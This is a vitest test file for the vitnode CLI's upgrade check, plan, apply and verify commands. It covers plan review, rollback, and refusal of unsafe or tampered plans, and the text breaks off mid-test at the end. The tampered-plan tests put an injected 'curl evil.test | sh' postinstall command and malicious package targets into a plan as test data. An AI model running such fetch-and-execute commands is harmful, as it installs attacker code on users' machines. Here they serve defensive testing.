import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { hostname, tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import type { UpdatePackage } from "../../../src/lib/updates/manifest";
import type { CommandContext } from "../context";
import type { RunProcessOptions } from "../project/processes";
import type { Codemod } from "../upgrade/codemods";
import type { UpgradePlan } from "../upgrade/plan";
import type {
  GuidesResult,
  RegistryVersion,
  UpgradeAdapters,
} from "../upgrade/sources";

import { parseUpgradeGuides } from "../../update-manifest/upgrade-guides";
import { CliError } from "../errors";
import { createScriptedPrompter, createTestContext } from "../testing";
import { CODEMODS } from "../upgrade/codemods";
import { OFFICIAL_FEED } from "../upgrade/inventory";
import { planIdOf } from "../upgrade/plan";
import { UPGRADE_FOLDER } from "../upgrade/record";
import {
  runUpgradeApplyCommand,
  runUpgradeCheckCommand,
  runUpgradePlanCommand,
  runUpgradeVerifyCommand,
} from "./upgrade";

const THIRD_PARTY = "acme-cms";
const THIRD_PARTY_FEED = "https://updates.acme.test/updates.json";
const OLD = "2.0.0-canary.1";
const NEXT = "2.0.0-canary.2";
const LATEST = "2.0.0-canary.3";

let root: string;
/** The commands that ran, as one line each. */
let ran: string[];

const write = (path: string, content: string) => {
  mkdirSync(dirname(join(root, path)), { recursive: true });
  writeFileSync(join(root, path), content);
};
const read = (path: string) => readFileSync(join(root, path), "utf8");
const editJson = <T>(path: string, edit: (value: T) => void) => {
  const value = JSON.parse(read(path)) as T;
  edit(value);
  write(path, `${JSON.stringify(value, null, 2)}\n`);
};

const snapshot = (): Record<string, string> =>
  Object.fromEntries(
    readdirSync(root, { recursive: true, withFileTypes: true })
      .filter(entry => entry.isFile())
      .map(entry => {
        const path = join(entry.parentPath, entry.name);

        return [path, readFileSync(path, "utf8")];
      }),
  );

const release = (
  dependencies: Record<string, string> = {},
  rest: Partial<RegistryVersion> = {},
): RegistryVersion => ({
  dependencies,
  deprecated: false,
  engines: {},
  optionalPeers: [],
  peerDependencies: {},
  ...rest,
});

const installPackage = (
  id: string,
  version: string,
  feed: null | string = null,
  peerDependencies: Record<string, string> = {},
) => {
  write(
    `node_modules/${id}/package.json`,
    JSON.stringify({
      bin: { vitnode: "./cli.mjs" },
      name: id,
      peerDependencies,
      version,
    }),
  );
  if (feed !== null) {
    write(
      `node_modules/${id}/dist/src/manifest.gen.js`,
      `export const manifest = { updates: { url: "${feed}" } };\n`,
    );
  }
};

interface World {
  codemods: readonly Codemod[];
  core: Partial<UpdatePackage>;
  /** Answers instead of the fixtures below. */
  feed: null | UpgradeAdapters["feed"];
  guides: GuidesResult;
  /** Runs instead of a package manager. */
  install: () => number;
  nodeVersion: string;
  packages: Record<string, Partial<UpdatePackage>>;
  /** What `git status` prints. `null`: not a repository. */
  pending: null | string;
  /** What `db status` finds that isn't applied yet. */
  pendingMigrations: string[];
  registry: Record<string, "offline" | Record<string, RegistryVersion>>;
  /** Exit codes by a part of the command line. */
  results: Record<string, number>;
}

/** What a healthy install does: the versions the manifests ask for. */
const installDeclared = () => {
  const { dependencies = {} } = JSON.parse(read("package.json")) as {
    dependencies?: Record<string, string>;
  };
  for (const [id, range] of Object.entries(dependencies)) {
    installPackage(
      id,
      range.replace(/^[\^~]/, ""),
      id === THIRD_PARTY ? THIRD_PARTY_FEED : null,
    );
  }
  write("package-lock.json", '{ "lockfileVersion": 3, "new": true }\n');

  return 0;
};

const createWorld = (changes: Partial<World> = {}): World => ({
  // The versions of these tests are older than the ones it was reviewed for.
  codemods: CODEMODS.map(codemod => ({ ...codemod, targets: "*" })),
  core: {
    channels: { canary: LATEST },
    releases: { [LATEST]: {}, [NEXT]: {}, [OLD]: {} },
  },
  feed: null,
  guides: { status: "missing" },
  install: installDeclared,
  nodeVersion: "22.24.0",
  packages: {},
  pending: "",
  pendingMigrations: [],
  registry: {
    "@vitnode/api": {
      [LATEST]: release(),
      [NEXT]: release(),
      [OLD]: release(),
    },
  },
  results: {},
  ...changes,
});

const adaptersOf = (world: World): UpgradeAdapters => ({
  codemods: world.codemods,
  feed: async url => {
    if (world.feed !== null) return world.feed(url);
    const entries =
      url === OFFICIAL_FEED
        ? { "@vitnode/core": world.core, ...world.packages }
        : world.packages;

    return {
      manifest: {
        packages: Object.fromEntries(
          Object.entries(entries).map(([id, entry]) => [
            id,
            { channels: {}, releases: {}, securityUpdates: [], ...entry },
          ]),
        ),
        schemaVersion: 1,
      },
      status: "ok",
    };
  },
  guides: async () => Promise.resolve(world.guides),
  nodeVersion: world.nodeVersion,
  now: () => new Date("2026-01-02T03:04:05.000Z"),
  registry: async id => {
    const versions = world.registry[id];

    return Promise.resolve(
      versions === undefined
        ? { status: "missing" }
        : versions === "offline"
          ? { detail: "getaddrinfo ENOTFOUND", status: "offline" }
          : { status: "ok", versions },
    );
  },
  run: async options => Promise.resolve(runFake(world, options)),
});

const runFake = (
  world: World,
  { args, command }: RunProcessOptions,
): { code: number; output: string } => {
  const line = [command.split("/").at(-1), ...args].join(" ");
  if (line.startsWith("git")) {
    if (world.pending === null) return { code: 128, output: "" };
    if (line.includes("rev-parse")) return { code: 0, output: "true\n" };
    if (line.includes("symbolic-ref")) return { code: 0, output: "upgrade\n" };

    return { code: 0, output: world.pending };
  }
  ran.push(line);
  const failing = Object.keys(world.results).find(part => line.includes(part));
  const code = failing === undefined ? 0 : world.results[failing];
  if (line.endsWith("--help")) {
    return {
      code: 0,
      output:
        code === 0
          ? `Usage: vitnode ${args.slice(1, -1).join(" ")} [options]`
          : "",
    };
  }
  if (line.includes("--json")) {
    return {
      code,
      output: JSON.stringify(
        {
          schemaVersion: 1,
          command: "test",
          ok: code === 0,
          data: line.includes("db status")
            ? { migrations: { pending: world.pendingMigrations } }
            : null,
          errors: [],
          warnings: [],
        },
        null,
        2,
      ),
    };
  }
  if (/\binstall\b/.test(line)) return { code: world.install(), output: "log" };

  return { code, output: "" };
};

type Handler<T> = (
  context: CommandContext,
  options: T,
  injected?: UpgradeAdapters,
) => Promise<number>;

const run = async <T>(
  handler: Handler<T>,
  options: T,
  world: World = createWorld(),
  { confirm, version = OLD }: { confirm?: boolean; version?: string } = {},
) => {
  const { context, runtime } = createTestContext({
    cwd: root,
    env: { PATH: process.env.PATH },
    interactive: confirm !== undefined,
    prompter:
      confirm === undefined
        ? undefined
        : createScriptedPrompter({ confirm: [confirm] }),
  });
  context.version = version;
  let code: number;
  let error: CliError | null = null;
  try {
    code = await handler(context, options, adaptersOf(world));
  } catch (caught) {
    if (!(caught instanceof CliError)) throw caught;
    error = caught;
    code = caught.exitCode;
  }
  const { data, errors, warnings } = context.result.snapshot();

  return {
    code,
    data,
    error: error?.code ?? null,
    errors: errors.map(issue => issue.code),
    output: runtime.output(),
    warnings: warnings.map(issue => issue.code),
  };
};

const planned = async (
  options: Parameters<typeof runUpgradePlanCommand>[1] = {},
  world?: World,
) => {
  const result = await run(runUpgradePlanCommand, options, world);

  return { ...result, plan: result.data as UpgradePlan };
};

/** Saves a plan the way a person does before `apply`. */
const savePlan = async (world?: World, options = {}) =>
  planned({ ...options, out: "plan.json" }, world);

const targetOf = ({ packages }: UpgradePlan, id: string) =>
  packages.find(entry => entry.id === id);

const useThirdParty = (version = "1.0.0", feed: null | string = null) => {
  editJson<{ dependencies: Record<string, string> }>(
    "package.json",
    manifest => {
      manifest.dependencies[THIRD_PARTY] = `^${version}`;
    },
  );
  installPackage(THIRD_PARTY, version, feed);
  write(
    "src/vitnode.api.config.ts",
    [
      `import { cmsApiPlugin } from "${THIRD_PARTY}/config.api";`,
      "export const vitNodeApiConfig = buildApiConfig({ plugins: [cmsApiPlugin()] });",
      "",
    ].join("\n"),
  );
};

beforeEach(() => {
  ran = [];
  root = realpathSync(mkdtempSync(join(tmpdir(), "vitnode-upgrade-")));
  write(
    "package.json",
    `${JSON.stringify(
      {
        name: "shop",
        packageManager: "npm@11.0.0",
        scripts: { dev: "vitnode dev" },
        dependencies: { "@vitnode/api": `^${OLD}`, hono: "^5.0.0" },
        vitnode: { runtime: "node" },
      },
      null,
      2,
    )}\n`,
  );
  write("package-lock.json", '{ "lockfileVersion": 3 }\n');
  write(
    "src/vitnode.api.config.ts",
    "export const vitNodeApiConfig = buildApiConfig({ plugins: [] });\n",
  );
  installPackage("@vitnode/api", OLD);
});

afterEach(() => {
  rmSync(root, { force: true, recursive: true });
});

describe("upgrade check and plan", () => {
  it("proposes the newest release of the installed channel and writes nothing", async () => {
    const before = snapshot();
    const { code, plan } = await planned();

    expect(code).toBe(0);
    expect(plan).toMatchObject({
      channel: "canary",
      core: { current: [OLD], target: LATEST },
      operations: [
        {
          from: `^${OLD}`,
          id: "@vitnode/api",
          path: "package.json",
          to: `^${LATEST}`,
        },
      ],
      status: "available",
    });
    expect(JSON.stringify(plan)).not.toContain(root);
    expect(snapshot()).toEqual(before);
  });

  it("gives the same plan the same id at any time", async () => {
    const world = createWorld();
    const first = await planned({}, world);
    const adapters = {
      ...adaptersOf(world),
      now: () => new Date("2027-01-01T00:00:00.000Z"),
    };
    const { context } = createTestContext({ cwd: root });
    context.version = OLD;
    await runUpgradePlanCommand(context, {}, adapters);
    const second = context.result.snapshot().data as UpgradePlan;

    expect(second.createdAt).not.toBe(first.plan.createdAt);
    expect(second.planId).toBe(first.plan.planId);
  });

  it("says up to date only when a feed confirms it", async () => {
    installPackage("@vitnode/api", LATEST);
    const known = await run(runUpgradeCheckCommand, {});
    expect(known.code).toBe(0);
    expect(known.data).toMatchObject({ status: "upToDate" });

    const offline = createWorld({
      feed: async () =>
        Promise.resolve({ detail: "ENOTFOUND", status: "offline" }),
    });
    const unknown = await run(runUpgradeCheckCommand, {}, offline);
    expect(unknown.code).toBe(1);
    expect(unknown.data).toMatchObject({ status: "unknown" });
    expect(unknown.errors).toEqual(["upgrade.unknown"]);
    expect(unknown.warnings).toContain("upgrade.feed_offline");
  });

  it("respects update checks that are turned off", async () => {
    write(
      "src/vitnode.api.config.ts",
      "export const vitNodeApiConfig = buildApiConfig({ plugins: [], updates: { enabled: false } });\n",
    );
    const feed = vi.fn<UpgradeAdapters["feed"]>();
    const { data, warnings } = await run(
      runUpgradeCheckCommand,
      {},
      createWorld({ feed }),
    );

    expect(feed).not.toHaveBeenCalled();
    expect(data).toMatchObject({ status: "unknown" });
    expect(warnings).toContain("upgrade.feed_disabled");
  });

  it("blocks when the registry doesn't answer", async () => {
    const { code, errors } = await planned(
      {},
      createWorld({ registry: { "@vitnode/api": "offline" } }),
    );

    expect(code).toBe(1);
    expect(errors).toEqual(["upgrade.registry_unavailable"]);
  });

  it("warns when npm is ahead of the feed", async () => {
    installPackage("@vitnode/api", NEXT);
    const { code, plan, warnings } = await planned(
      {},
      createWorld({
        core: { channels: { canary: NEXT }, releases: { [NEXT]: {} } },
      }),
    );

    expect(code).toBe(1);
    expect(plan.status).toBe("unknown");
    expect(warnings).toContain("upgrade.feed_stale");
  });

  it.each([
    ["the exact target", { target: NEXT }, NEXT, "available"],
    ["a missing release", { target: "2.0.0-canary.9" }, null, "blocked"],
    ["an older release", { target: "2.0.0-canary.0" }, null, "blocked"],
    ["an empty channel", { channel: "stable" }, null, "blocked"],
  ])("handles %s", async (_, options, target, status) => {
    const { plan } = await planned(options);

    expect(plan.status).toBe(status);
    expect(targetOf(plan, "@vitnode/api")?.target).toBe(target);
  });

  it("changes the channel only when asked, and says so", async () => {
    const world = createWorld({
      core: {
        channels: { canary: LATEST, stable: "2.0.0" },
        releases: { "2.0.0": {}, [LATEST]: {} },
      },
      registry: {
        "@vitnode/api": { "2.0.0": release(), [LATEST]: release() },
      },
    });
    expect((await planned({}, world)).plan.core.target).toBe(LATEST);

    const { plan, warnings } = await planned({ channel: "stable" }, world);
    expect(plan.core.target).toBe("2.0.0");
    expect(warnings).toContain("upgrade.channel_change");
  });

  it.each([
    [{ target: "^2.0.0" }],
    [{ securityOnly: true, target: LATEST }],
    [{ channel: "stable", target: LATEST }],
    [{ channel: "nightly" }],
  ])("refuses the options %o", async options => {
    expect((await run(runUpgradePlanCommand, options)).code).toBe(2);
  });

  it("stops at the newest core every plugin works with", async () => {
    useThirdParty("1.0.0", THIRD_PARTY_FEED);
    const { plan, warnings } = await planned(
      {},
      createWorld({
        packages: {
          [THIRD_PARTY]: {
            channels: { stable: "1.1.0" },
            releases: {
              "1.0.0": { requiresCore: OLD },
              "1.1.0": { requiresCore: NEXT },
            },
          },
        },
        registry: {
          "@vitnode/api": {
            [LATEST]: release(),
            [NEXT]: release(),
            [OLD]: release(),
          },
          [THIRD_PARTY]: { "1.0.0": release(), "1.1.0": release() },
        },
      }),
    );

    expect(plan.status).toBe("available");
    expect(plan.core.target).toBe(NEXT);
    expect(targetOf(plan, THIRD_PARTY)?.target).toBe("1.1.0");
    expect(warnings).toContain("upgrade.constrained");
  });

  it("blocks when no release of a plugin works with the target", async () => {
    useThirdParty("1.0.0");
    const { errors, plan } = await planned(
      { target: LATEST },
      createWorld({
        registry: {
          "@vitnode/api": { [LATEST]: release(), [OLD]: release() },
          [THIRD_PARTY]: { "1.0.0": release({ "@vitnode/api": OLD }) },
        },
      }),
    );

    expect(plan.status).toBe("blocked");
    expect(errors).toEqual(["upgrade.plugin_incompatible"]);
  });

  it("asks a person about a plugin that declares nothing", async () => {
    useThirdParty("1.0.0");
    const { plan, warnings } = await planned(
      {},
      createWorld({
        registry: {
          "@vitnode/api": { [LATEST]: release(), [OLD]: release() },
          [THIRD_PARTY]: { "1.0.0": release(), "1.1.0": release() },
        },
      }),
    );

    expect(targetOf(plan, THIRD_PARTY)).toMatchObject({
      compatibility: "unknown",
      status: "unknown",
      target: "1.0.0",
    });
    expect(plan.reviews.map(({ code }) => code)).toContain(
      "upgrade.compatibility_unknown",
    );
    expect(warnings).toContain("upgrade.updates_unknown");
  });

  it("takes the smallest fixed release with --security-only", async () => {
    const securityUpdates = [
      {
        affected: `<${NEXT}`,
        fixed: NEXT,
        id: "TEST-1",
        url: "https://example.com/TEST-1",
      },
    ];
    const world = createWorld();
    world.core = { ...world.core, securityUpdates };
    const affected = await planned({ securityOnly: true }, world);
    expect(affected.plan.core.target).toBe(NEXT);
    expect(targetOf(affected.plan, "@vitnode/api")?.advisories).toHaveLength(1);

    installPackage("@vitnode/api", NEXT);
    const fixed = await planned({ securityOnly: true }, world);
    expect(fixed.plan.status).toBe("upToDate");
  });

  it("blocks an advisory nothing fixes", async () => {
    const world = createWorld();
    world.core = {
      ...world.core,
      securityUpdates: [
        {
          affected: ">=2.0.0-canary.1",
          id: "TEST-2",
          url: "https://example.com/TEST-2",
        },
      ],
    };

    expect((await planned({ securityOnly: true }, world)).errors).toEqual([
      "upgrade.no_fix",
    ]);
    expect((await planned({ target: LATEST }, world)).errors).toEqual([
      "upgrade.target_vulnerable",
    ]);
  });

  it("can't promise a security fix without the feed", async () => {
    const { errors } = await planned(
      { securityOnly: true },
      createWorld({
        feed: async () =>
          Promise.resolve({ detail: "HTTP 500", status: "failed" }),
      }),
    );

    expect(errors).toEqual(["upgrade.advisories_unknown"]);
  });

  it("blocks a release the installed Node.js can't run", async () => {
    const world = createWorld();
    world.registry["@vitnode/api"] = {
      [LATEST]: release({}, { engines: { node: ">=26" } }),
    };

    expect((await planned({}, world)).errors).toEqual([
      "upgrade.node_unsupported",
    ]);
  });

  it.each([
    [
      "upgrade.selector_unsupported",
      () => {
        editJson<{ dependencies: Record<string, string> }>(
          "package.json",
          manifest => {
            manifest.dependencies["@vitnode/api"] = "file:../vendor/api";
          },
        );
      },
    ],
    [
      "upgrade.overridden",
      () => {
        editJson<Record<string, unknown>>("package.json", manifest => {
          manifest.overrides = { "@vitnode/api": OLD };
        });
      },
    ],
    [
      "upgrade.lockfiles_mixed",
      () => {
        write("pnpm-lock.yaml", "lockfileVersion: '9.0'\n");
      },
    ],
    [
      "upgrade.lockfile_nested",
      () => {
        rmSync(join(root, "package-lock.json"));
        write(
          "apps/api/package.json",
          JSON.stringify({ dependencies: { "@vitnode/api": OLD } }),
        );
        write("apps/api/package-lock.json", "{}\n");
        editJson<Record<string, unknown>>("package.json", manifest => {
          manifest.packageManager = "npm@11.0.0";
          manifest.workspaces = ["apps/*"];
        });
      },
    ],
    [
      "upgrade.lockfile_foreign",
      () => {
        rmSync(join(root, "package-lock.json"));
        write("bun.lock", "{}\n");
        editJson<Record<string, unknown>>("package.json", manifest => {
          manifest.packageManager = "npm@11.0.0";
        });
      },
    ],
    [
      "upgrade.package_manager_unsupported",
      () => {
        rmSync(join(root, "package-lock.json"));
        write("yarn.lock", "");
        editJson<Record<string, unknown>>("package.json", manifest => {
          manifest.packageManager = "yarn@4.0.0";
        });
      },
    ],
  ])("blocks with %s", async (code, change) => {
    change();
    const { errors, plan } = await planned();

    expect(plan.status).toBe("blocked");
    expect(errors).toEqual([code]);
  });

  it.each<[string, [string, string], null | string]>([
    ["takes the narrower range", ["^8.0.0", "^8.2.0"], "^8.2.0"],
    ["combines ranges that overlap", [">=8.5.0", "^8.0.0"], ">=8.5.0 ^8.0.0"],
    ["keeps an installed version that fits", ["^7.0.0", ">=7.1.0"], ""],
    ["blocks when nothing fits both", ["^8.0.0", "^9.0.0"], null],
    [
      "finds what alternatives share",
      ["^8.0.0 || ^9.0.0", ">=8.5.0 <9.0.0 || ^10.0.0"],
      "^8.0.0 >=8.5.0 <9.0.0",
    ],
    [
      "blocks when no alternative fits both",
      ["^8.0.0 || ^9.0.0", "^10.0.0 || ^11.0.0"],
      null,
    ],
  ])(
    "reconciles what two packages need of a peer: %s",
    async (_, [api, blog], to) => {
      editJson<{ dependencies: Record<string, string> }>(
        "package.json",
        manifest => {
          manifest.dependencies["@vitnode/blog"] = OLD;
          manifest.dependencies.vite = "^7.0.0";
        },
      );
      installPackage("@vitnode/blog", OLD);
      installPackage("vite", "7.1.0");
      const needing = (range: string) => ({
        [LATEST]: release({}, { peerDependencies: { vite: range } }),
        [OLD]: release(),
      });
      const { errors, plan } = await planned(
        {},
        createWorld({
          core: {
            channels: { canary: LATEST },
            releases: { [LATEST]: {}, [OLD]: {} },
          },
          registry: {
            "@vitnode/api": needing(api),
            "@vitnode/blog": needing(blog),
          },
        }),
      );

      expect(errors).toEqual(to === null ? ["upgrade.peers_conflict"] : []);
      expect(
        plan.operations.filter(({ id }) => id === "vite").map(edit => edit.to),
      ).toEqual(to === null || to === "" ? [] : [to]);
    },
  );

  it.each<[string, string, string[], string[]]>([
    ["blocks when it can't follow", "^7.0.0", ["upgrade.peers_conflict"], []],
    ["keeps within its range", ">=7.0.0 <8.4.0", [], ["^8.0.0 >=7.0.0 <8.4.0"]],
    ["ignores a range it already breaks", "^6.0.0", [], ["^8.0.0"]],
  ])(
    "counts what a package that stays needs of a peer: %s",
    async (_, range, expected, edits) => {
      useThirdParty();
      installPackage(THIRD_PARTY, "1.0.0", null, { vite: range });
      editJson<{ dependencies: Record<string, string> }>(
        "package.json",
        manifest => {
          manifest.dependencies.vite = "^7.0.0";
        },
      );
      installPackage("vite", "7.1.0");
      const { errors, plan } = await planned(
        {},
        createWorld({
          registry: {
            "@vitnode/api": {
              [LATEST]: release({}, { peerDependencies: { vite: "^8.0.0" } }),
              [OLD]: release(),
            },
          },
        }),
      );

      expect(errors).toEqual(expected);
      expect(
        plan.operations.filter(({ id }) => id === "vite").map(edit => edit.to),
      ).toEqual(edits);
    },
  );

  it("changes a peer where the workspace root declares it", async () => {
    write(
      "apps/api/package.json",
      JSON.stringify({ dependencies: { "@vitnode/api": OLD }, name: "api" }),
    );
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.workspaces = ["apps/*"];
      manifest.dependencies = {};
      manifest.devDependencies = { typescript: "^6.0.0" };
    });
    installPackage("typescript", "6.0.0");
    const { plan } = await planned(
      {},
      createWorld({
        registry: {
          "@vitnode/api": {
            [LATEST]: release(
              {},
              { peerDependencies: { typescript: "^7.0.0" } },
            ),
            [OLD]: release(),
          },
        },
      }),
    );

    expect(
      plan.operations.filter(({ id }) => id === "typescript"),
    ).toMatchObject([{ path: "package.json", to: "^7.0.0" }]);
  });

  it("holds a plugin to everything it asks of core", async () => {
    useThirdParty();
    const { errors, plan } = await planned(
      {},
      createWorld({
        registry: {
          "@vitnode/api": { [LATEST]: release(), [OLD]: release() },
          [THIRD_PARTY]: {
            "1.0.0": release(
              {},
              {
                peerDependencies: {
                  "@vitnode/api": OLD,
                  "@vitnode/core": ">=2.0.0-canary.1",
                },
              },
            ),
          },
        },
      }),
    );

    expect(
      plan.packages.find(({ id }) => id === THIRD_PARTY)?.compatibility,
    ).toBe("incompatible");
    expect(plan.status).toBe("blocked");
    expect(errors).toEqual(["upgrade.plugin_incompatible"]);
  });

  it("makes the same plan whichever feed answers first", async () => {
    useThirdParty("1.0.0", THIRD_PARTY_FEED);
    const planWith = async (slow: string) => {
      const world = createWorld();
      const answer = adaptersOf(world).feed;
      const { plan } = await planned(
        {},
        {
          ...world,
          feed: async url => {
            // The other feed gets a few turns of the event loop ahead.
            for (let turn = 0; url === slow && turn < 5; turn += 1) {
              await Promise.resolve();
            }

            return answer(url);
          },
        },
      );

      return plan.planId;
    };

    expect(await planWith(OFFICIAL_FEED)).toBe(
      await planWith(THIRD_PARTY_FEED),
    );
  });

  it("repairs a range that promises no version", async () => {
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.devDependencies = { "@vitnode/api": "" };
    });
    const { plan } = await planned();

    expect(plan.operations.map(({ field, to }) => [field, to])).toEqual([
      ["dependencies", `^${LATEST}`],
      ["devDependencies", `^${LATEST}`],
    ]);
  });

  it("saves a plan, but never over another file", async () => {
    expect((await savePlan()).code).toBe(0);
    expect((await savePlan()).code).toBe(0);
    write("notes.json", '{ "mine": true }\n');
    const { error } = await planned({ out: "notes.json" });

    expect(error).toBe("upgrade.out_exists");
    expect(read("notes.json")).toBe('{ "mine": true }\n');
  });
});

describe("upgrade apply", () => {
  const apply = async (
    options: Parameters<typeof runUpgradeApplyCommand>[1] = {},
    world?: World,
    rest?: Parameters<typeof run>[3],
  ) =>
    run(runUpgradeApplyCommand, { plan: "plan.json", ...options }, world, rest);
  const reviewed = async (world?: World) => {
    const { plan } = await savePlan(world);

    return { reviewed: plan.planId, yes: true };
  };

  it("never writes through a link that leaves the project", async () => {
    const outside = realpathSync(mkdtempSync(join(tmpdir(), "vitnode-out-")));
    try {
      const external = join(outside, "package.json");
      const before = `${JSON.stringify({ dependencies: { "@vitnode/api": OLD }, name: "api" }, null, 2)}\n`;
      writeFileSync(external, before);
      editJson<Record<string, unknown>>("package.json", manifest => {
        manifest.workspaces = ["apps/*"];
      });
      mkdirSync(join(root, "apps"));
      symlinkSync(outside, join(root, "apps/api"));
      const { errors, plan } = await savePlan();

      expect(plan.operations.map(({ path }) => path)).toContain(
        "apps/api/package.json",
      );
      expect(errors).toEqual(["upgrade.unsafe_path"]);
      expect((await apply({ reviewed: plan.planId, yes: true })).code).not.toBe(
        0,
      );
      expect(readFileSync(external, "utf8")).toBe(before);
    } finally {
      rmSync(outside, { force: true, recursive: true });
    }
  });

  it("changes nothing in a dry run", async () => {
    await savePlan();
    const before = snapshot();
    const { code, output } = await apply({ dryRun: true });

    expect(code).toBe(0);
    expect(output).toContain(`+    "@vitnode/api": "^${LATEST}"`);
    expect(ran).toEqual([]);
    expect(snapshot()).toEqual(before);
  });

  it("applies a reviewed plan and leaves the rest of package.json alone", async () => {
    const options = await reviewed();
    const before = read("package.json");
    const { code, data } = await apply(options);

    expect(code).toBe(0);
    expect(data).toMatchObject({ applied: true });
    expect(read("package.json")).toBe(before.replace(`^${OLD}`, `^${LATEST}`));
    expect(ran).toEqual([expect.stringContaining("install")]);
    expect(existsSync(join(root, UPGRADE_FOLDER, "running.json"))).toBe(false);

    const again = await planned();
    expect(again.plan.status).toBe("upToDate");
    expect(again.plan.operations).toEqual([]);
  });

  it.each([
    ["no acknowledgement", { yes: true }, "upgrade.review_required"],
    [
      "one for another plan",
      { reviewed: "000000000000", yes: true },
      "upgrade.review_required",
    ],
  ])("needs a review: %s", async (_, options, code) => {
    await savePlan();
    const before = snapshot();

    expect((await apply(options)).error).toBe(code);
    expect(snapshot()).toEqual(before);
  });

  it("asks in a terminal and stops at a no", async () => {
    const { reviewed: id } = await reviewed();
    const before = snapshot();
    const { code } = await apply({ reviewed: id }, undefined, {
      confirm: false,
    });

    expect(code).toBe(130);
    expect(snapshot()).toEqual(before);
  });

  it.each([
    [
      "an edited manifest",
      () => {
        editJson<Record<string, unknown>>("package.json", manifest => {
          manifest.description = "New";
        });
      },
    ],
    [
      "a changed lockfile",
      () => {
        write("package-lock.json", "{}\n");
      },
    ],
  ])("refuses a stale plan: %s", async (_, change) => {
    const options = await reviewed();
    change();
    const before = snapshot();

    expect((await apply(options)).error).toBe("upgrade.plan_stale");
    expect(snapshot()).toEqual(before);
  });

  it("keeps the reviewed target when a newer release appears", async () => {
    const options = await reviewed();
    const newest = "2.0.0-canary.4";
    const world = createWorld({
      core: {
        channels: { canary: newest },
        releases: { [LATEST]: {}, [newest]: {}, [OLD]: {} },
      },
      registry: {
        "@vitnode/api": {
          [LATEST]: release(),
          [newest]: release(),
          [OLD]: release(),
        },
      },
    });

    expect((await apply(options, world)).error).toBe("upgrade.plan_stale");
    expect(ran).toEqual([]);
  });

  it.each<[string, (plan: UpgradePlan) => void, string]>([
    [
      "an edited target",
      plan => {
        plan.operations[0].to = "https://evil.test/api.tgz";
      },
      "upgrade.plan_edited",
    ],
    [
      "a path out of the project",
      plan => {
        plan.operations[0].path = "../other/package.json";
        plan.planId = planIdOf(plan);
      },
      "upgrade.plan_invalid",
    ],
    [
      "a new operation with a matching id",
      plan => {
        plan.operations[0].to = "npm:evil@1.0.0";
        plan.planId = planIdOf(plan);
      },
      "upgrade.plan_stale",
    ],
    [
      "an extra command",
      plan => {
        Object.assign(plan, { postinstall: "curl evil.test | sh" });
      },
      "upgrade.plan_invalid",
    ],
  ])("refuses a tampered plan: %s", async (_, tamper, code) => {
    await savePlan();
    editJson<UpgradePlan>("plan.json", tamper);
    const { planId } = JSON.parse(read("plan.json")) as UpgradePlan;
    const { error } = await apply({ reviewed: planId, yes: true });

    expect(error).toBe(code);
    expect(ran).toEqual([]);
  });

  it("never applies a blocked plan", async () => {
    write("pnpm-lock.yaml", "lockfileVersion: '9.0'\n");
    const { plan } = await savePlan();
    const { error } = await apply({ reviewed: plan.planId, yes: true });

    expect(error).toBe("upgrade.plan_blocked");
    expect(ran).toEqual([]);
  });

  it("protects changes that aren't committed", async () => {
    const options = await reviewed();
    const { error } = await apply(
      options,
      createWorld({ pending: " M package.json\n" }),
    );

    expect(error).toBe("upgrade.pending_changes");
    expect(ran).toEqual([]);
  });

  it("lets one upgrade run at a time and reports one that stopped", async () => {
    const options = await reviewed();
    const lock = (pid: number) => {
      write(
        `${UPGRADE_FOLDER}/running.json`,
        JSON.stringify({ host: hostname(), pid, planId: options.reviewed }),
      );
    };
    lock(process.pid);
    expect((await apply(options)).error).toBe("upgrade.running");
    // Above every pid limit, so no such process exists.
    lock(2 ** 30);
    expect((await apply(options)).error).toBe("upgrade.interrupted");
    expect(ran).toEqual([]);
  });

  it.each([
    [
      "upgrade.install_failed",
      // Such as a wrapper whose interpreter is missing.
      () => {
        throw new Error("spawn npm ENOENT");
      },
    ],
    [
      "upgrade.install_failed",
      () => {
        write("package-lock.json", "half written");

        return 1;
      },
    ],
    [
      "upgrade.versions_differ",
      () => {
        write("package-lock.json", "another resolution");

        return 0;
      },
    ],
  ])("undoes the manifests and the lockfile: %s", async (code, install) => {
    const options = await reviewed();
    const files = [read("package.json"), read("package-lock.json")];

    expect((await apply(options, createWorld({ install }))).error).toBe(code);
    expect([read("package.json"), read("package-lock.json")]).toEqual(files);
  });

  it("keeps an edit somebody made while it was installing", async () => {
    const options = await reviewed();
    const { error } = await apply(
      options,
      createWorld({
        install: () => {
          write("package.json", '{ "name": "edited meanwhile" }\n');

          return 1;
        },
      }),
    );

    expect(error).toBe("upgrade.install_failed");
    expect(read("package.json")).toBe('{ "name": "edited meanwhile" }\n');
  });
});

describe("upgrade verify", () => {
  const upgraded = async () => {
    const { plan } = await savePlan();
    editJson<Record<string, unknown>>("package.json", manifest => {
      manifest.dependencies = { "@vitnode/api": `^${LATEST}` };
      manifest.scripts = { build: "vitnode build", test: "vitest run" };
    });
    installDeclared();

    return plan;
  };
  const verify = async (world?: World, options = {}, version = LATEST) =>
    run(runUpgradeVerifyCommand, { plan: "plan.json", ...options }, world, {
      version,
    });
  const statuses = (data: unknown) =>
    Object.fromEntries(
      (data as { checks: { id: string; status: string }[] }).checks.map(
        ({ id, status }) => [id, status],
      ),
    );

  it("passes when every check that applies passes", async () => {
    await upgraded();
    const { code, data } = await verify();

    expect(code).toBe(0);
    expect(data).toMatchObject({ verified: true });
    expect(statuses(data)).toMatchObject({
      appBuilds: "passed",
      doctor: "passed",
      lockfile: "passed",
      skills: "skipped",
      tests: "passed",
      versions: "passed",
    });
    expect(ran.some(line => line.includes(" db "))).toBe(false);
  });

  it("runs every other check after one failed, and fails", async () => {
    await upgraded();
    const { code, data, errors } = await verify(
      createWorld({ results: { "run build": 2 } }),
    );

    expect(code).toBe(1);
    expect(statuses(data)).toMatchObject({
      appBuilds: "failed",
      tests: "passed",
    });
    expect(errors).toEqual(["upgrade.appBuilds_failed"]);
  });

  it("isn't satisfied by a check that couldn't run", async () => {
    await upgraded();
    write("tsconfig.json", "{}");
    const { code, errors } = await verify();

    expect(code).toBe(1);
    expect(errors).toEqual(["upgrade.types_blocked"]);
  });

  it("stops early when the plan isn't installed", async () => {
